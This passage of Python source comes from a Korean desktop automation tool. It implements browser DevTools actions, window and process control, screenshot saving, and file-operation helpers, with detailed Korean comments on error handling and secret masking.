            timeout = self._positive_or_default(action.get("timeout", 10.0), 10.0) * \
                unit_to_seconds_multiplier(action.get("timeout_unit", "s"))
            deadline = self._now() + timeout
            while self.is_running:
                # 전체 실행 제한시간과 일시중지를 여기서도 듣는다. 화면 인식 클릭의 "지정
                # 시간 동안 반복"이 이미 지키는 선이고, 이 대기도 최대 몇 분씩 붙잡을
                # 수 있으므로 같아야 한다(명령 실행의 _await_command와 같은 사정).
                self._check_global_duration()
                outcome = self._cdp_evaluate(connection, self._JS_EXISTS % quoted)
                if (outcome or {}).get("found"):
                    return True, None
                if self._now() >= deadline:
                    return False, None
                self._sleep_with_check(self.BROWSER_POLL, False)
            return True, None   # 사용자가 세웠다. 실패가 아니다.

        if op == "click":
            outcome = self._cdp_evaluate(connection, self._JS_CLICK % quoted)
        elif op == "fill":
            outcome = self._cdp_evaluate(
                connection, self._JS_FILL % (quoted, self._js_literal(value)))
        else:  # read
            outcome = self._cdp_evaluate(connection, self._JS_READ % quoted)
            if (outcome or {}).get("found"):
                return True, str(outcome.get("text") or "")
        problem = (outcome or {}).get("problem")
        if problem:
            raise ValueError(f"'{selector}': {self._JS_PROBLEMS.get(problem, problem)}")
        return bool((outcome or {}).get("found")), None

    @staticmethod
    def _browser_value(outcome):
        """페이지가 준 값을 변수에 담을 모양으로. 숫자는 숫자로 둔다(조건에서 견주려면
        그래야 한다). 객체는 사람이 읽을 수 있게 JSON 글자로 만든다."""
        import json

        if isinstance(outcome, bool):
            return 1.0 if outcome else 0.0
        if isinstance(outcome, (int, float)):
            return float(outcome)
        if outcome is None:
            return ""
        if isinstance(outcome, str):
            return outcome
        try:
            return json.dumps(outcome, ensure_ascii=False)
        except Exception:
            return str(outcome)

    def _browser_login_probe(self, runner):
        """웹 단계가 실패한 페이지가 로그인 화면처럼 보이는지 본다(비밀번호 칸·로그인 주소). 칸의 값은 읽지 않는다.
        로그인이 풀린 것을 '대상을 못 찾음'으로만 알리면 사용자는 멀쩡한 단계를 의심한다."""
        probe = getattr(runner, "login_state", None)
        if probe is None:
            return
        try:
            self._browser_login_hint = probe() or None
        except Exception:
            self._browser_login_hint = None

    # 흔한 Playwright·브라우저 오류를 한국어로(4차 점검 C4). (찾을 글, 알릴 말) - 앞에서부터 처음 맞는 것.
    BROWSER_ERROR_PLAIN = (
        ("executable doesn't exist", "이 PC에서 Microsoft Edge를 찾지 못했습니다 - Edge를 설치하거나 업데이트하세요."),
        ("distribution 'msedge' is not found", "이 PC에서 Microsoft Edge를 찾지 못했습니다 - Edge를 설치하거나 업데이트하세요."),
        ("has been closed", "브라우저 창이 닫혀 계속할 수 없습니다 - 다음 웹 액션은 새 창에서 시작합니다."),
        ("err_internet_disconnected", "인터넷에 연결되어 있지 않습니다."),
        ("err_name_not_resolved", "주소를 찾지 못했습니다 - 주소 철자와 인터넷 연결을 확인하세요."),
        ("err_connection_refused", "사이트에 연결하지 못했습니다(연결 거부) - 주소나 사이트 상태를 확인하세요."),
        ("err_connection_timed_out", "사이트가 응답하지 않습니다(연결 시간 초과)."),
        ("err_cert_", "사이트의 보안 인증서가 올바르지 않아 열지 않았습니다."),
    )

    def _plain_browser_error(self, action, exc):
        """영어 오류 원문 대신 무엇을 하면 되는지 말한다. 모르는 오류면 그대로 돌려준다(원문은 괄호에 남긴다)."""
        text = str(exc) or type(exc).__name__
        lowered = text.lower()
        plain = None
        if (action.get("backend") or "cdp") == "managed" and not self._managed_browser_error_is_soft(exc):
            try:
                from backend.managed_browser import edge_remote_debugging_blocked
                if edge_remote_debugging_blocked():
                    plain = ("회사 정책으로 Edge 자동 조종(원격 디버깅)이 꺼져 있어 🧭 RUNNIVE가 여는 Edge를 사용할 수 없습니다 - "
                             "🌐 RUNNIVE 안 브라우저나 화면(클릭·텍스트) 방식으로 변경하거나, IT 담당자에게 문의하세요.")
            except Exception:
                plain = None
        if plain is None:
            match = re.search(r"timeout (\d+)ms exceeded", lowered)
            if match:
                seconds = int(match.group(1)) / 1000
                plain = f"정해 둔 시간({seconds:g}초) 안에 끝나지 않았습니다."
        if plain is None:
            plain = next((message for needle, message in self.BROWSER_ERROR_PLAIN if needle in lowered), None)
        if plain is None:
            return exc
        # 자르기 **전에** 가린다 - 서버는 통째로 같은 값만 찾아 가려서, 잘린 보안 키의 앞부분이 기록에 남았다.
        from backend.credentials import _scrub_value
        known = set(self.__dict__.get("_resolved_secrets") or ()) | {
            v for v in self.run_secret_values() if len(v) >= self.MASK_MIN_SECRET_LEN}
        lines = _scrub_value(text.strip(), sorted(known)).splitlines()
        first = lines[0][:160] if lines else type(exc).__name__
        return RuntimeError(f"{plain} (원문: {first})")

    def _browser_failed(self, action, label, op, exc):
        if self._uses_secret_input(action.get("value")) and not getattr(exc, "secret_safe", False):
            exc = self._secret_safe_error(exc)
        self._last_browser_error_kind = type(exc).__name__
        exc = self._plain_browser_error(action, exc)
        self._last_browser_error = str(exc) or type(exc).__name__
        if self.dry_run and self.is_running:
            # 리허설에서 못 한 것은 **실행 실패가 아니다** - 결과는 리허설 줄("⚠ 확인하지 못함")로만
            # 알린다(_dry_run_browser_step). 실패 기록·실패 알림으로 남기면 실행 실패 카드가 뜨고,
            # 대신 해 본 단계라면 확인하지도 않은 실제 브라우저가 실패한 것처럼 보인다.
            # "실패하면 매크로 정지"인 단계는 리허설도 실제 실행처럼 여기서 멈춘다.
            if (action.get("on_error") or "continue") == "stop":
                self.is_running = False
                raise MacroTriggerException()
            return
        # **사용자가 F10으로 세운 것은 실패가 아니다.** 정지는 연결을 바로 닫으므로
        # (_close_browser_connection) 진행 중이던 요청은 "연결이 닫혔습니다"로 튄다.
        # 그걸 실패로 기록하면 실패 요약이 "브라우저 작업에 실패했습니다"라고 말하고,
        # 사용자는 멀쩡한 선택자를 의심하게 된다 - 명령 실행·프로세스 대기가 지키는
        # 것과 같은 선이다.
        if not self.is_running:
            return
        self._log_and_notify(f"'{label}': 브라우저 작업에 실패했습니다({op})", exc,
                             once_key=f"browser_fail:{label}")
        login = getattr(self, "_browser_login_hint", None)
        login_note = (f" 로그인 화면으로 보입니다({login}) - 로그아웃됐을 수 있습니다. 해당 브라우저에서 "
                      "로그인하면 다음 실행부터 유지됩니다." if login else "")
        if login and self.update_status:
            self.update_status(f"🔑 '{label}': 로그인 화면으로 보입니다({login}).")
        on_error = self._on_error_choice(action, f"브라우저 {op} 작업에 실패했습니다. {exc}", login=login)
        # 읽기 같은 '값을 돌려주는' 동작이 실패한 채 계속 가면 변수를 **비운다** - 그대로 두면 지난번(어제) 값이 남아,
        # "제목이 비어 있지 않으면 '오늘 제목: …' 알림"이 실패한 날에도 어제 제목으로 성공처럼 알렸다(2026-11-23 처음 쓰는
        # 사람 시험 19차 a). 멈추는 선택이면 변수는 그대로다(아래 _after_on_error가 멈춘다). 실패는 그대로 기록한다.
        var_name = str(action.get("var_name") or "").strip()
        # 글자를 돌려주는 동작만(읽기·스크립트) - '있나 확인'은 비우면 0처럼 읽혀 로그인 화면이 '없음' 갈래로 갈 수 있다
        # (test_ai_safety_gaps: 로그인 화면의 0은 없음이 아니다). 그쪽은 예전처럼 건드리지 않는다.
        cleared = bool(var_name) and op in ("read", "eval") and on_error != "stop"
        clear_note = f" 변수 '{var_name}'은(는) 비웠습니다(지난 값으로 잘못 가지 않게)." if cleared else ""
        self._record_failure(
            "browser_login_required" if login else "browser_failed",
            f"'{label}': 브라우저 {op} 작업에 실패했습니다.{login_note}{clear_note}",
            detail=str(exc),
            outcome=self.ON_ERROR_OUTCOME[on_error], action=action)
        self._after_on_error(on_error)
        if cleared and self.is_running:
            self.variables[var_name] = ""
            self._mark_variable_changed(var_name)

    # ── 🪟 창 크기·위치 조절 / ⚙️ 프로그램 확인·종료 ────────────────────────────
    #
    # 창 닫기(close_window)와 나란한 짝이다. 그쪽은 "없애기"만 하고, 이쪽은 **치우고
    # 부르고 놓는다** - 최소화·최대화·복원·맨 앞으로·위치 옮기기.
    #
    # 프로그램 쪽은 **창이 없는 것까지 본다.** 백그라운드 변환 도구, 창을 아직 안 띄운
    # 시작 직후처럼 창 목록으로는 안 잡히는 경우가 자동화에서는 오히려 흔하다.
    #
    # wait(⏳ 창 표시 대기)는 창을 건드리지 않고 **뜨기를 기다리기만** 한다. 서버·.ams 해석기가
    # 이 목록을 그대로 가져다 쓴다(한 곳) - 예전엔 세 곳에 따로 적혀 있었다.
    WINDOW_OPS = ("minimize", "maximize", "restore", "focus", "move", "wait")
    WINDOW_WAIT_DEFAULT_SECONDS = 10.0
    WINDOW_TARGETS = ("foreground", "bound", "match")
    PROCESS_OPS = ("running", "wait_exit", "kill")
    PROCESS_OPS_RETURN_VALUE = ("running", "wait_exit")
    PROCESS_POLL = 0.2

    def _resolve_window_target(self, action, label):
        """이 액션이 다룰 창 하나. 못 찾으면 (None, 설명)."""
        target = action.get("target") or "match"
        if target == "foreground":
            return window_utils.foreground_window(), "맨 앞 창"
        if target == "bound":
            return self._current_bound_hwnd, "이 사이클에 연결된 창"
        title = self._expand_placeholders(
            action.get("title_pattern") or "", label=label).strip()
        process = self._expand_placeholders(
            action.get("process_name") or "", label=label).strip() or None
        if not title and not process:
            raise ValueError("다룰 창의 제목이나 프로그램 이름이 필요합니다.")
        found = window_utils.find_windows(title, process)
        return (found[0]["hwnd"] if found else None), f'"{title or process}"'

    def _window_wait_seconds(self, action):
        """⏳ 창 표시 대기의 제한 시간(초). 없거나 잘못되면 10초, 프로그램 실행의 창 기다리기처럼 600초를 넘지 않는다."""
        try:
            seconds = float(action.get("timeout", self.WINDOW_WAIT_DEFAULT_SECONDS)) * \
                unit_to_seconds_multiplier(action.get("timeout_unit", "s"))
        except (TypeError, ValueError, OverflowError):
            seconds = self.WINDOW_WAIT_DEFAULT_SECONDS
        if not math.isfinite(seconds) or seconds <= 0:
            seconds = self.WINDOW_WAIT_DEFAULT_SECONDS
        return min(seconds, self.LAUNCH_WAIT_MAX_SECONDS)

    def _wait_for_window_to_appear(self, action, label):
        """⏳ 제목(일부)·프로그램 이름에 맞는 창이 보일 때까지 기다린다. 이미 떠 있으면 바로 넘어가되 그렇다고 알린다.
        프로그램 실행의 창 기다리기(_wait_for_launched_window)와 같은 길을 쓴다 - 정지·일시정지가 먹고(_interruptible_poll_sleep),
        일시정지한 동안은 시간을 세지 않으며(_now), 끝내 안 뜨면 그 단계의 실패('실패하면'을 따른다), 정지는 실패가 아니다."""
        title = self._expand_placeholders(action.get("title_pattern") or "", label=label).strip()
        process = self._expand_placeholders(action.get("process_name") or "", label=label).strip() or None
        if not title and not process:
            self._step_failed(action, f"'{label}': 기다릴 창의 제목이나 프로그램 이름이 비어 있습니다",
                              ValueError("title_pattern"), once_key=f"winwait_empty:{label}")
            return
        what = f"‘{title or process}’ 창"
        wait = self._window_wait_seconds(action)
        own = os.getpid()       # Ornel 자기 창(제목에 같은 글이 들어 있을 수 있다)은 보지 않는다
        found = window_utils.find_shown_windows(title, process, exclude_pid=own)
        if found:
            if self.update_status:
                self.update_status(f"⏳ '{label}': {what}이 이미 열려 있어 바로 진행합니다 ({found[0].get('title', '')})")
            return
        if self.update_status:
            self.update_status(f"⏳ '{label}': {what}이 표시되기를 기다립니다(최대 {wait:g}초)")
        deadline = self._now() + wait
        while self.is_running and self._now() < deadline:
            self._interruptible_poll_sleep(self.LAUNCH_WINDOW_POLL_SECONDS)
            found = window_utils.find_shown_windows(title, process, exclude_pid=own)
            if found:
                if self.update_status:
                    self.update_status(f"⏳ '{label}': {what}이 표시됐습니다 ({found[0].get('title', '')})")
                return
        if not self.is_running:
            return      # 사용자가 세웠다. 실패가 아니다.
        self._step_failed(action, f"'{label}': {what}이 {wait:g}초 안에 표시되지 않았습니다",
                          TimeoutError("지정한 창을 찾지 못했습니다"), once_key=f"winwait_timeout:{label}")

    def _window_control(self, action):
        op = action.get("op") or "focus"
        label = action.get("name") or ("창 표시 대기" if op == "wait" else "창 크기·위치 조절")
        if op not in self.WINDOW_OPS:
            self._step_failed(action, f"'{label}': 알 수 없는 창 동작입니다: {op}",
                                 ValueError(op), once_key=f"winctl_op:{op}")
            return
        if op == "wait":
            self._wait_for_window_to_appear(action, label)
            return

        try:
            hwnd, described = self._resolve_window_target(action, label)
        except Exception as exc:
            self._step_failed(action, f"'{label}': 다룰 창을 찾지 못했습니다", exc,
                                 once_key=f"winctl_find:{label}")
            return

        if not hwnd:
            # 창이 없는 것은 실패다(창 닫기와 다르다). 닫기는 "이미 없으면 목적 달성"이지만
            # 최소화·포커스는 대상이 있어야 뜻이 있고, 없는데 넘어가면 그 다음 클릭이
            # 엉뚱한 창으로 간다.
            self._log_and_notify(f"'{label}': 다룰 창을 찾지 못했습니다({described})",
                                 LookupError(described), once_key=f"winctl_none:{label}")
            self._record_failure("window_not_found",
                                 f"'{label}': 다룰 창을 찾지 못했습니다.",
                                 detail=str(described), outcome="이 액션을 건너뜀",
                                 action=action)
            return

        was_minimized = op in ("restore", "move") and window_utils.is_minimized(hwnd)
        try:
            if op == "minimize":
                ok = window_utils.minimize_window(hwnd)
            elif op == "maximize":
                ok = window_utils.maximize_window(hwnd)
            elif op == "restore":
                ok = window_utils.restore_window(hwnd)
            elif op == "focus":
                ok = window_utils.focus_window(hwnd)
            else:
                # 최소화된 창은 SetWindowPos가 성공이라면서 아무것도 안 바꾼다 - 먼저 복원한다.
                if was_minimized:
                    window_utils.restore_window(hwnd)
                ok = window_utils.align_window(
                    hwnd, self._int_or(action.get("x"), 0), self._int_or(action.get("y"), 0),
                    self._int_or(action.get("width"), 1280),
                    self._int_or(action.get("height"), 720)) and not window_utils.is_minimized(hwnd)
        except Exception as exc:
            self._step_failed(action, f"'{label}': 창을 다루지 못했습니다({op})", exc,
                                 once_key=f"winctl_fail:{label}")
            return

        # **최소화/최대화/복원도 실패한다.** 창을 찾은 뒤 실제로 다루기까지 사이에
        # 대상 프로그램이 닫히면(흔한 경쟁 상황) ShowWindow는 아무 일도 안 하고 False를
        # 돌려준다. 예전에는 그 값을 버리고 "🪟 메모장 최소화"를 띄웠다 - 사용자는 창이
        # 치워졌다고 믿는데 그대로 있으니, 뒤따르는 좌표 클릭이 엉뚱한 창에 꽂힌다.
        # 형제인 focus와 move는 이미 검사하고 있었다.
        #
        # 반환값만 보지 않고 **결과를 눈으로도 확인한다.** ShowWindow의 반환값은 "이전에
        # 보이던 창이면 0이 아님"이라, 최대화가 안 되는 창(최대화 단추가 없는 도구 창)에
        # 최대화를 걸면 True를 돌려주면서 아무 일도 안 일어난다. 상태는 즉시(실측 0ms)
        # 안정되므로 기다릴 필요가 없다.
        보여야할모습 = {"minimize": "최소화", "maximize": "최대화", "restore": "보통"}.get(op)
        if 보여야할모습:
            지금 = ("최소화" if window_utils.is_minimized(hwnd) else
                  "최대화" if window_utils.is_maximized(hwnd) else "보통")
            # 최대화한 채 최소화했던 창은 복원하면 Windows가 최대화 상태로 되돌린다 - 그것도 복원이다.
            if was_minimized and 지금 == "최대화":
                지금 = 보여야할모습
            if not ok or 지금 != 보여야할모습:
                안된이유 = ("창이 이미 닫혔습니다" if not ok
                        else f"창이 {지금} 상태 그대로입니다")
                self._log_and_notify(
                    f"'{label}': 창을 {보여야할모습} 상태로 만들지 못했습니다 ({안된이유})",
                    RuntimeError(described), once_key=f"winctl_state:{label}:{op}")
                self._record_failure(
                    "window_operation_failed",
                    f"'{label}': 창을 {보여야할모습} 상태로 만들지 못했습니다.",
                    detail=f"{described} - {안된이유}", outcome="이 액션을 건너뜀",
                    action=action)
                return

        if ok and op == "focus":
            self._note_last_input_window(seen=hwnd)   # 일부러 앞으로 가져온 창 - 다음 비밀값은 이 창으로 간다
        if not ok and op == "focus":
            # **Windows가 막는 정상적인 실패다.** 아무 프로그램이나 남의 창을 앞으로
            # 끌어오게 두면 타이핑 중에 창이 튀어나와 비밀번호가 엉뚱한 곳에 들어간다.
            # 조용히 넘어가면 뒤따르는 클릭이 엉뚱한 창에 꽂히므로 반드시 알린다.
            self._log_and_notify(
                f"'{label}': Windows가 창을 앞으로 가져오는 것을 차단했습니다"
                f" (사용자가 다른 창을 사용하고 있을 때 일어납니다)",
                RuntimeError(described), once_key=f"winctl_focus:{label}")
            self._record_failure("window_focus_denied",
                                 f"'{label}': 창을 맨 앞으로 가져오지 못했습니다.",
                                 detail=str(described), outcome="계속 진행", action=action)
            return
        if not ok and op == "move":
            # SetWindowPos reports a real failure with False. Claiming success here is dangerous:
            # relative coordinates in following actions are then resolved against a window that
            # never moved to the configured position.
            self._log_and_notify(
                f"'{label}': 창의 위치와 크기를 이동하지 못했습니다",
                RuntimeError(described), once_key=f"winctl_move:{label}")
            self._record_failure(
                "window_operation_failed",
                f"'{label}': 창의 위치와 크기를 이동하지 못했습니다.",
                detail=str(described), outcome="이 액션을 건너뜀", action=action)
            return
        if self.update_status:
            op_labels = {"minimize": "최소화", "maximize": "최대화", "restore": "복원",
                         "focus": "맨 앞으로", "move": "위치·크기 변경함"}
            self.update_status(f"🪟 {described} {op_labels.get(op, op)}")

    def _process_control(self, action):
        label = action.get("name") or "프로그램 확인·종료"
        op = action.get("op") or "running"
        if op not in self.PROCESS_OPS:
            self._step_failed(action, f"'{label}': 알 수 없는 프로그램 동작입니다: {op}",
                                 ValueError(op), once_key=f"procctl_op:{op}")
            return

        name = self._expand_placeholders(
            action.get("process_name") or "", label=label).strip()
        if not name:
            self._step_failed(action, f"'{label}': 프로그램 이름이 비어 있습니다",
                                 ValueError("process_name"), once_key=f"procctl_empty:{label}")
            return

        pids = window_utils.find_processes(name)
        # 못 찾았는데 확장자가 없다. Windows 프로그램 이름은 거의 다 .exe로 끝나므로
        # ("System"처럼 예외가 있긴 하다) 오타일 가능성이 크다. **여기서 말해주지 않으면
        # 아무 표시도 안 남는다**: wait_exit는 빈 목록을 "이미 끝나 있습니다"로 읽어
        # 성공 처리하고 넘어가고(결과 변수도 1.0), running은 "실행 중이 아님"으로,
        # kill은 "실행 중이 아닙니다 — 건너뜁니다"로 조용히 지나간다. 정작 그 프로그램은
        # 화면에 멀쩡히 떠 있는데 매크로만 끝난 줄 안다.
        # 실측: find_processes("python")은 0개, find_processes("python.exe")는 5개다.
        if not pids and "." not in name:
            self._warn_step(
                f"'{label}': '{name}'을(를) 찾지 못했습니다 - 프로그램 이름은 확장자까지 "
                f"입력해야 합니다(예: {name}.exe)",
                ValueError(name), once_key=f"procctl_noext:{label}:{name}")
        var_name = str(action.get("var_name") or "").strip()

        if op == "running":
            # 1/0 숫자로 담는다 - "돌고 있으면"을 조건으로 바로 걸 수 있어야 한다.
            if var_name:
                self.variables[var_name] = 1.0 if pids else 0.0
                self._mark_variable_changed(var_name)
            if self.update_status:
                self.update_status(
                    f"⚙️ '{name}' {'실행 중' if pids else '실행 중이 아님'}"
                    f"{f' ({len(pids)}개)' if len(pids) > 1 else ''}")
            return

        if op == "wait_exit":
            self._wait_for_process_exit(action, label, name, pids, var_name)
            return

        # kill - **강제 종료한다. 저장하지 않은 내용은 사라진다.**
        if not pids:
            if self.update_status:
                self.update_status(f"⚙️ '{name}'이(가) 실행 중이 아닙니다 — 건너뜁니다.")
            return
        killed = sum(1 for pid in pids if window_utils.terminate_process(pid))
        if self.update_status:
            self.update_status(f"⚙️ '{name}' {killed}/{len(pids)}개를 강제 종료했습니다.")
        if killed < len(pids):
            self._step_failed(action, 
                f"'{label}': '{name}' 일부를 종료하지 못했습니다"
                f" ({len(pids) - killed}개 - 관리자 권한이 필요할 수 있습니다)",
                PermissionError(name), once_key=f"procctl_kill:{label}")

    def _wait_for_process_exit(self, action, label, name, pids, var_name):
        """그 프로그램이 끝날 때까지 기다린다.

        **반드시 제한 시간이 있다.** 무한정 기다리면 대상이 안 끝날 때 매크로가 통째로
        멈추고 F10도 안 먹는다 - 명령 실행이 지키는 것과 같은 선이다. 기다리는 동안
        짧게 끊어 확인해서 정지가 바로 듣는다."""
        timeout = self._positive_or_default(action.get("timeout", 60.0), 60.0) * \
            unit_to_seconds_multiplier(action.get("timeout_unit", "s"))
        if not pids:
            # 이미 끝나 있는 것은 성공이다. 여기서 기다리면 영영 안 끝나는 대기가 된다 -
            # 프로그램을 켜고 트리거를 준비하는 사이에 이미 끝나버리는 것은 드문 일이
            # 아니라 기본 상황이다(신호 보관함이 있는 이유와 같다).
            if var_name:
                self.variables[var_name] = 1.0
                self._mark_variable_changed(var_name)
            if self.update_status:
                self.update_status(f"⚙️ '{name}'은(는) 이미 끝나 있습니다.")
            return

        if self.update_status:
            self.update_status(f"⚙️ '{name}'이(가) 끝나기를 기다립니다.")
        deadline = self._now() + timeout
        while self.is_running:
            self._check_global_duration()
            if all(window_utils.process_is_gone(pid) for pid in pids):
                if var_name:
                    self.variables[var_name] = 1.0
                    self._mark_variable_changed(var_name)
                if self.update_status:
                    self.update_status(f"⚙️ '{name}'이(가) 끝났습니다.")
                return
            if self._now() >= deadline:
                break
            self._sleep_with_check(self.PROCESS_POLL, False)

        if not self.is_running:
            return   # 사용자가 세웠다. 실패가 아니다.
        if var_name:
            self.variables[var_name] = 0.0
            self._mark_variable_changed(var_name)
        self._log_and_notify(
            f"'{label}': '{name}'이(가) 제한 시간 안에 끝나지 않았습니다",
            TimeoutError(name), once_key=f"procctl_timeout:{label}")
        on_error = self._on_error_choice(
            action, f"'{name}'이(가) 제한 시간({timeout:g}초) 안에 끝나지 않았습니다.")
        self._record_failure("process_wait_timeout",
                             f"'{label}': '{name}'이(가) 제한 시간 안에 끝나지 않았습니다.",
                             detail=f"제한 시간 {timeout:g}초",
                             outcome=self.ON_ERROR_OUTCOME[on_error],
                             action=action)
        self._after_on_error(on_error)

    # ── 📸 화면 저장 ──────────────────────────────────────────────────
    #
    # 스크린샷은 원래도 찍혔지만 **알림에 딸려 나가거나 실패 기록에 붙을 때뿐**이었다.
    # "지금 이 화면을 이 폴더에 남겨라"가 없어서, 밤새 돌린 자동화가 어디서 무엇을 했는지
    # 나중에 확인할 방법이 없었다.
    SCREENSHOT_AREAS = ("screen", "region", "window")

    def _save_screenshot(self, action):
        import os

        label = action.get("name") or "화면 저장"
        area = action.get("area") or "screen"
        if area not in self.SCREENSHOT_AREAS:
            self._step_failed(action, f"'{label}': 알 수 없는 저장 범위입니다: {area}",
                                 ValueError(area), once_key=f"shot_area:{area}")
            return

        raw_path = self._expand_placeholders(action.get("path") or "", label=label).strip()
        if not raw_path:
            self._step_failed(action, f"'{label}': 저장할 경로가 비어 있습니다",
                                 ValueError("path"), once_key=f"shot_nopath:{label}")
            return
        # 경로에 `%Y-%m-%d_%H%M%S` 같은 시각 형식을 그대로 쓸 수 있게 한다. 증거로 남기는
        # 그림은 **매번 이름이 달라야** 하는데, 그러려고 시각 담기 액션을 따로 두게 하면
        # 액션 두 개짜리 일이 된다.
        #
        # 다만 Windows 경로에도 %는 나온다 - `%TEMP%`처럼 환경변수를 쓰는 것이 흔하다.
        # **환경변수를 먼저 펼치는** 이유가 그것이다. 안 그러면 strftime이 그 %를 시각
        # 형식으로 읽어 `%TEMP%`가 오류를 낸다.
        #
        # **그래도 애매함이 남는다.** 환경변수를 펼친 뒤 남은 `%d`가 "날짜"인지 그냥
        # 이름의 일부인지는 알 방법이 없다 - 둘 다 맞는 해석이다. 그래서 `C:\d%data\`는
        # 조용히 `C:\d20ata\`가 된다(실측). 오류가 아니라서 아래 except도 안 걸린다.
        # 사용자는 자기가 만든 적 없는 폴더에 증거 그림이 쌓이고, 나중에 못 찾는다.
        #
        # 고르는 일을 대신해 줄 수는 없으니 **바뀐 것을 보이게** 한다 - % 때문에 경로가
        # 달라졌으면 저장 안내에 바뀐 뒤의 경로를 통째로 보여준다. 글자 그대로의 %를
        # 쓰고 싶으면 `%%`로 적으면 된다(strftime 규칙).
        # '바탕화면\증거.png'처럼 적는 것은 📁 파일 작업과 같은 규칙으로 푼다.
        expanded = self.resolve_user_path(raw_path)
        try:
            path = time.strftime(expanded)
        except ValueError:
            # 남은 %가 시각 형식이 아니다. 적은 그대로 쓰되 **조용히 넘어가지 않는다** -
            # 사용자는 그 %가 무언가로 바뀔 것이라 기대하고 적었을 가능성이 높고,
            # 그대로 두면 이름에 %가 든 폴더가 새로 생긴다.
            self._warn_step(
                f"'{label}': 경로의 %를 해석하지 못해 입력한 그대로 사용합니다: {expanded}",
                ValueError(raw_path), once_key=f"shot_percent:{label}")
            path = expanded
        timed = path != expanded
        if os.path.isdir(path):         # '바탕화면'처럼 폴더만 적었다 - 그 안에 시각이 든 이름으로
            path = os.path.join(path, datetime.now().strftime("%Y-%m-%d_%H%M%S_%f")[:-3] + ".png")
        elif not os.path.splitext(path)[1]:
            path += ".png"

        try:
            image = self._crop_for_screenshot(area, action, label)
            parent = os.path.dirname(os.path.abspath(path))
            if parent:
                os.makedirs(parent, exist_ok=True)
            image.save(path)
        except Exception as exc:
            self._log_and_notify(f"'{label}': 화면을 저장하지 못했습니다", exc,
                                 once_key=f"shot_fail:{label}")
            self._record_failure("screenshot_failed",
                                 f"'{label}': 화면을 저장하지 못했습니다.",
                                 detail=f"{exc}\n경로: {path}",
                                 outcome="계속 진행", action=action)
            return

        var_name = str(action.get("var_name") or "").strip()
        if var_name:
            # 저장한 **실제** 경로를 담는다(시각 형식이 펼쳐진 뒤의 것). 이게 없으면
            # 뒤에 오는 액션이 방금 만든 파일을 가리킬 방법이 없다.
            self.variables[var_name] = os.path.abspath(path)
            self._mark_variable_changed(var_name)
        if self.update_status:
            if timed:
                # %가 무언가로 바뀌었다. 무엇이 됐는지 안 보여주면, 자기가 만든 적 없는
                # 폴더에 그림이 쌓여도 알아채지 못한다(위 주석 참고).
                self.update_status(
                    f"📸 화면을 저장했습니다: {os.path.abspath(path)}"
                    f" (적으신 '{expanded}'의 %를 시각으로 변경했습니다)")
            else:
                # 이름만 적었으면 어느 폴더에 저장됐는지 모른다 - 전체 경로를 보인다.
                self.update_status(f"📸 화면을 저장했습니다: {os.path.abspath(path)}")

    def _crop_for_screenshot(self, area, action, label):
        screenshot, ox, oy = self._grab_screen()
        if area == "screen":
            return screenshot

        if area == "window":
            # 사이클에 창을 바인딩해 두었을 때만 뜻이 있다. 없으면 화면 전체로 넘어가지
            # 않고 분명히 실패한다 - 조용히 다른 것을 찍으면 증거로 쓸 수 없다.
            rect = self._current_bound_window_rect
            if not rect:
                raise ValueError(
                    "이 사이클에 연결된 창이 없습니다(사이클 설정에서 창을 연결하세요).")
            left, top, right, bottom = rect
            box = (left - ox, top - oy, right - ox, bottom - oy)
        else:
            regions = action.get("search_regions") or []
            if not regions:
                raise ValueError("저장할 영역이 지정되지 않았습니다.")
            region = self._region_to_image(regions[0], screenshot, (ox, oy))
            if not region:
                raise ValueError("지정한 영역이 현재 화면 밖입니다.")
            box = tuple(int(v) for v in region)

        x1, y1, x2, y2 = box
        x1, y1 = max(0, int(x1)), max(0, int(y1))
        x2 = min(screenshot.width, int(x2))
        y2 = min(screenshot.height, int(y2))
        if x2 <= x1 or y2 <= y1:
            raise ValueError("저장할 영역이 화면 안에 없습니다.")
        return screenshot.crop((x1, y1, x2, y2))

    # ── 📁 파일·폴더 작업 ───────────────────────────────────────────
    #
    # **삭제는 기본이 휴지통이다.** 자동화 도구가 남의 파일을 조용히 영구 삭제하면
    # 되돌릴 방법이 없다 - 창 닫기가 프로세스를 죽이지 않는 것과 같은 선이다.
    # 영구 삭제는 사용자가 따로 켜야 하고, 그때도 아래 보호 경로는 거절한다.
    #
    # 덮어쓰기도 기본이 꺼져 있다. "복사했더니 원래 있던 게 없어졌다"는 되돌릴 수 없다.
    FILE_OPS = ("exists", "copy", "move", "delete", "mkdir", "read", "write",
                "append", "append_row", "replace", "list", "size")
    FILE_OPS_RETURN_VALUE = ("exists", "read", "list", "size")
    FILE_OP_LABELS = {"exists": "있는지 확인", "copy": "복사",
                      "move": "이동/이름 변경", "delete": "삭제",
                      "mkdir": "폴더 만들기", "read": "읽기", "write": "쓰기",
                      "append": "이어 쓰기", "append_row": "표에 한 줄 추가", "replace": "텍스트 변경", "list": "목록", "size": "크기"}
    FILE_MAX_READ = 8 * 1024 * 1024
    FILE_ENCODING_AUTO = "utf-8-sig"      # 화면의 '자동'
    FILE_ENCODINGS = ("utf-8-sig", "utf-8", "cp949", "euc-kr", "cp932", "utf-16")
    FILE_ENCODING_NAMES = {"utf-8-sig": "UTF-8", "utf-8": "UTF-8(BOM 없음)", "cp949": "CP949(구형 한글 형식)",
                           "euc-kr": "EUC-KR", "cp932": "Shift_JIS(일본어)", "utf-16": "UTF-16"}

    @classmethod
    def _read_text_file(cls, path, encoding, limit):
        """파일 글자를 `limit+1`자까지 읽는다. 기본(utf-8-sig)은 **자동**이다: UTF-16 표식이 있으면 UTF-16으로,
        UTF-8로 안 읽히면 옛 한글(CP949)로 한 번 더 읽는다. 엑셀·옛 프로그램이 저장한 한글 txt·csv는 흔히 CP949라,
        예전엔 영어 오류("'utf-8' codec can't decode byte ...")로 멈췄다. 사용자가 고른 인코딩은 그대로 쓰고,
        안 맞으면 무엇을 바꾸면 되는지 한국어로 말한다."""
        encoding = str(encoding or "utf-8-sig")
        candidates = [encoding]
        if encoding == cls.FILE_ENCODING_AUTO:
            with open(path, "rb") as handle:
                head = handle.read(2)
            # 두 번째 후보는 이 PC의 옛 코드표다(한국어 Windows는 cp949, 일본어는 cp932) - cp949로 고정해 두었더니
            # 일본어 PC의 Shift_JIS 파일이 오류 없이 깨진 한글로 들어갔다(4차 점검 다른 나라 Windows).
            candidates = (["utf-16"] if head in (b"\xff\xfe", b"\xfe\xff")
                          else ["utf-8-sig", window_utils.legacy_encoding()])
        for candidate in candidates:
            try:
                with open(path, "r", encoding=candidate) as handle:
                    return handle.read(limit + 1)
            except UnicodeDecodeError:
                continue
